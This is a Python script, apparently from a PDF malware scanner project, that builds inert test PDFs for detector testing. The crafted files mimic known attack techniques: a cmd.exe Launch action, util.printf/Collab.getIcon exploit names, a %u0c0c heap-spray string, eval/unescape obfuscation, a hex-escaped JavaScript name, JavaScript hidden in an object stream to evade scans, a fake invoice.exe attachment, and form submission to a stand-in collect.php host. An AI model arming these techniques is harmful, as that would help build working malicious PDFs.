"""
Build the PDF test set as an encrypted zip (password: infected).

Run inside the MalSight image, so no test file is written loose on Windows:

    docker run --rm -v E:/Malsight/tests/pdf_corpus:/corpus:ro \
        -v E:/Malsight/inbox:/out --user root --entrypoint python \
        malsight:1.0 -I /corpus/build.py

Two sources:

* PDFs crafted here, byte by byte, one per technique malicious PDFs use. All
  are inert: scripts only show an alert, exploit API names sit in a function
  that is never called, the "heap spray" builds a string and stops, the
  launch action runs `cmd /c echo`, and the attachment named invoice.exe is a
  line of text. Hosts use the reserved .example TLD.
* Real-world PDFs from Mozilla pdf.js' test suite (Apache 2.0) at a pinned
  commit: a research paper, forms with calculation scripts, document-level
  actions and attachments - the false-positive controls.
"""
import hashlib
import io
import os
import urllib.request
import zlib

import pyzipper
from pypdf import PdfReader, PdfWriter

PDFJS_COMMIT = "57dead10694ead8fb21b97f7812fc95311a38ea1"
RAW = "https://raw.githubusercontent.com/mozilla/pdf.js/{0}/{1}"
PDFJS_FILES = [
    ("web/compressed.tracemonkey-pldi-09.pdf", "w_paper.pdf"),
    ("test/pdfs/acroform_calculation_order.pdf", "w_form_calculation.pdf"),
    ("test/pdfs/file_pdfjs_form.pdf", "w_form.pdf"),
    ("test/pdfs/doc_actions.pdf", "w_doc_actions.pdf"),
    ("test/pdfs/attachment.pdf", "w_attachment.pdf"),
    ("test/pdfs/annotation-link-text-popup.pdf", "w_links.pdf"),
]


# ---- a minimal PDF writer: exact control over every byte --------------------
def stream(data: bytes, extra: bytes = b"") -> bytes:
    return b"<< /Length %d %s>>\nstream\n" % (len(data), extra) + data + b"\nendstream"


def assemble(objects: dict, root: int = 1, version: bytes = b"1.7") -> bytes:
    out = bytearray(b"%PDF-" + version + b"\n%\xe2\xe3\xcf\xd3\n")
    offsets = {}
    for number in sorted(objects):
        offsets[number] = len(out)
        out += b"%d 0 obj\n" % number + objects[number] + b"\nendobj\n"
    xref, size = len(out), max(objects) + 1
    out += b"xref\n0 %d\n0000000000 65535 f \n" % size
    for number in range(1, size):
        out += (b"%010d 00000 n \n" % offsets[number]) if number in offsets \
            else b"0000000000 65535 f \n"
    out += b"trailer\n<< /Size %d /Root %d 0 R >>\nstartxref\n%d\n" % (size, root, xref)
    return bytes(out) + b"%%EOF\n"


def base(catalog: bytes = b"", page: bytes = b"", text: bytes = b"Meeting notes") -> dict:
    content = b"BT /F1 18 Tf 72 720 Td (" + text + b") Tj ET"
    return {
        1: b"<< /Type /Catalog /Pages 2 0 R " + catalog + b">>",
        2: b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R "
           b"/Resources << /Font << /F1 5 0 R >> >> " + page + b">>",
        4: stream(content),
        5: b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    }


def with_js(objects: dict, code: bytes, number: int = 6) -> dict:
    objects[number] = b"<< /S /JavaScript /JS %d 0 R >>" % (number + 1)
    objects[number + 1] = stream(code)
    return objects


def attachment(name: bytes, content: bytes) -> bytes:
    doc = base(catalog=b"/Names << /EmbeddedFiles << /Names [(" + name + b") 6 0 R] >> >> ")
    doc[6] = b"<< /Type /Filespec /F (" + name + b") /UF (" + name + b") /EF << /F 7 0 R >> >>"
    doc[7] = stream(content, b"/Type /EmbeddedFile ")
    return assemble(doc)


def objstm_js() -> bytes:
    """An auto-run JavaScript action hidden inside a compressed object
    stream, indexed by an XRef stream: a byte scan sees no /JavaScript."""
    doc = base(catalog=b"/OpenAction 6 0 R ")
    body = b"<< /S /JavaScript /JS (app.alert\\('MalSight object-stream test'\\)) >>"
    header = b"6 0 "
    objstm = zlib.compress(header + body)
    out = bytearray(b"%PDF-1.5\n%\xe2\xe3\xcf\xd3\n")
    offsets = {}
    for number in sorted(doc):
        offsets[number] = len(out)
        out += b"%d 0 obj\n" % number + doc[number] + b"\nendobj\n"
    offsets[8] = len(out)
    out += (b"8 0 obj\n<< /Type /ObjStm /N 1 /First %d /Filter /FlateDecode /Length %d >>\n"
            b"stream\n" % (len(header), len(objstm)) + objstm + b"\nendstream\nendobj\n")
    offsets[9] = len(out)
    rows = [b"\x00" + (0).to_bytes(4, "big") + (65535).to_bytes(2, "big")]
    for number in range(1, 10):
        if number == 6:
            rows.append(b"\x02" + (8).to_bytes(4, "big") + (0).to_bytes(2, "big"))
        elif number == 7:
            rows.append(b"\x00" + (0).to_bytes(4, "big") + (0).to_bytes(2, "big"))
        else:
            rows.append(b"\x01" + offsets[number].to_bytes(4, "big") + (0).to_bytes(2, "big"))
    table = b"".join(rows)
    out += (b"9 0 obj\n<< /Type /XRef /Size 10 /W [1 4 2] /Root 1 0 R /Length %d >>\n"
            b"stream\n" % len(table) + table + b"\nendstream\nendobj\n")
    out += b"startxref\n%d\n" % offsets[9]
    return bytes(out) + b"%%EOF\n"


def encrypted(source: bytes, user_password: str) -> bytes:
    writer = PdfWriter(clone_from=PdfReader(io.BytesIO(source)))
    writer.encrypt(user_password=user_password, owner_password="MalSight-owner",
                   algorithm="AES-128")
    buffer = io.BytesIO()
    writer.write(buffer)
    return buffer.getvalue()


def crafted() -> dict:
    files = {}
    files["p_clean.pdf"] = assemble(base())
    link = base(page=b"/Annots [6 0 R] ")
    link[6] = (b"<< /Type /Annot /Subtype /Link /Rect [72 700 300 720] "
               b"/A << /S /URI /URI (https://www.example.org/annual-report) >> >>")
    files["p_link.pdf"] = assemble(link)

    form = base(catalog=b"/AcroForm << /Fields [8 0 R] >> ", page=b"/Annots [8 0 R] ")
    with_js(form, b'AFSimple_Calculate("SUM", new Array("price", "tax"));')
    form[8] = (b"<< /Type /Annot /Subtype /Widget /FT /Tx /T (total) /Rect [72 600 200 620] "
               b"/P 3 0 R /AA << /C 6 0 R >> >>")
    files["p_js_form.pdf"] = assemble(form)

    files["p_js_openaction.pdf"] = assemble(with_js(
        base(catalog=b"/OpenAction 6 0 R "), b'app.alert("MalSight test - inert");'))
    files["p_js_exploit.pdf"] = assemble(with_js(
        base(catalog=b"/OpenAction 6 0 R "),
        b"// MalSight test: the exploit API names below are never called.\n"
        b"function never() { util.printf(\"%45000f\", 1.0); Collab.getIcon(\"N.\"); }\n"
        b"if (false) { never(); }\n"))
    spray = base(page=b"/Annots [8 0 R] ")
    with_js(spray, b"// MalSight test: builds the string, nothing else.\n"
                   b'var block = unescape("%u0c0c%u0c0c%u0c0c%u0c0c");\n'
                   b"var size = block.length;\n")
    spray[8] = b"<< /Type /Annot /Subtype /Link /Rect [72 700 300 720] /A 6 0 R >>"
    files["p_heap_spray.pdf"] = assemble(spray)
    # app.alert("MalSight") percent-encoded, decoded and evaluated by
    # document-level JavaScript (runs on open).
    hidden = "".join("%{0:02x}".format(c) for c in b'app.alert("MalSight")').encode()
    files["p_js_obfuscated.pdf"] = assemble(with_js(
        base(catalog=b"/Names << /JavaScript << /Names [(init) 6 0 R] >> >> "),
        b'eval(unescape("' + hidden + b'"));'))
    files["p_launch_cmd.pdf"] = assemble(base(
        catalog=b"/OpenAction << /S /Launch /Win << /F (cmd.exe) "
                b"/P (/c echo MalSight launch test - inert) >> >> "))
    files["p_launch_app.pdf"] = assemble(base(
        page=b"/AA << /O << /S /Launch /F (readme.txt) >> >> "))
    files["p_embedded_exe.pdf"] = attachment(
        b"invoice.exe", b"MalSight test attachment - plain text, not a program.")
    files["p_embedded_txt.pdf"] = attachment(b"notes.txt", b"Agenda: budget, hiring, Q3.")
    files["p_name_obfuscated.pdf"] = assemble(base(
        catalog=b"/OpenAction 6 0 R ") | {
        6: b"<< /S /J#61vaScript /JS 7 0 R >>",
        7: stream(b'app.alert("MalSight hex-name test");')})
    files["p_objstm_js.pdf"] = objstm_js()
    submit = base(catalog=b"/AcroForm << /Fields [6 0 R] >> ", page=b"/Annots [6 0 R] ")
    submit[6] = (b"<< /Type /Annot /Subtype /Widget /FT /Btn /Ff 65536 /T (signin) "
                 b"/Rect [72 600 200 620] /P 3 0 R /A << /S /SubmitForm /F << /FS /URL "
                 b"/F (https://login.malsight-test.example/collect.php) >> >> >>")
    files["p_submit_form.pdf"] = assemble(submit)
    files["p_header_offset.pdf"] = b"MalSight junk prefix. " * 8 + files["p_clean.pdf"]
    files["p_encrypted_empty.pdf"] = encrypted(files["p_js_openaction.pdf"], "")
    files["p_encrypted_unknown.pdf"] = encrypted(files["p_js_openaction.pdf"], "MalSight-2026")
    return files


def main() -> None:
    files = {}
    for source, name in PDFJS_FILES:
        url = RAW.format(PDFJS_COMMIT, source)
        with urllib.request.urlopen(url, timeout=60) as response:   # noqa: S310 - fixed host
            files[name] = response.read()
    files.update(crafted())

    manifest = ["# sha256  name  (w_* from mozilla/pdf.js commit {0})".format(PDFJS_COMMIT)]
    target = "/out/pdf-testset.zip"
    with pyzipper.AESZipFile(target, "w", compression=pyzipper.ZIP_DEFLATED,
                             encryption=pyzipper.WZ_AES) as zf:
        zf.setpassword(b"infected")
        for name in sorted(files):
            zf.writestr(name, files[name])
            manifest.append("{0}  {1}".format(hashlib.sha256(files[name]).hexdigest(), name))
        zf.writestr("SHA256SUMS", "\n".join(manifest) + "\n")
    print("\n".join(manifest))
    print(target, os.path.getsize(target), "bytes")


if __name__ == "__main__":
    main()
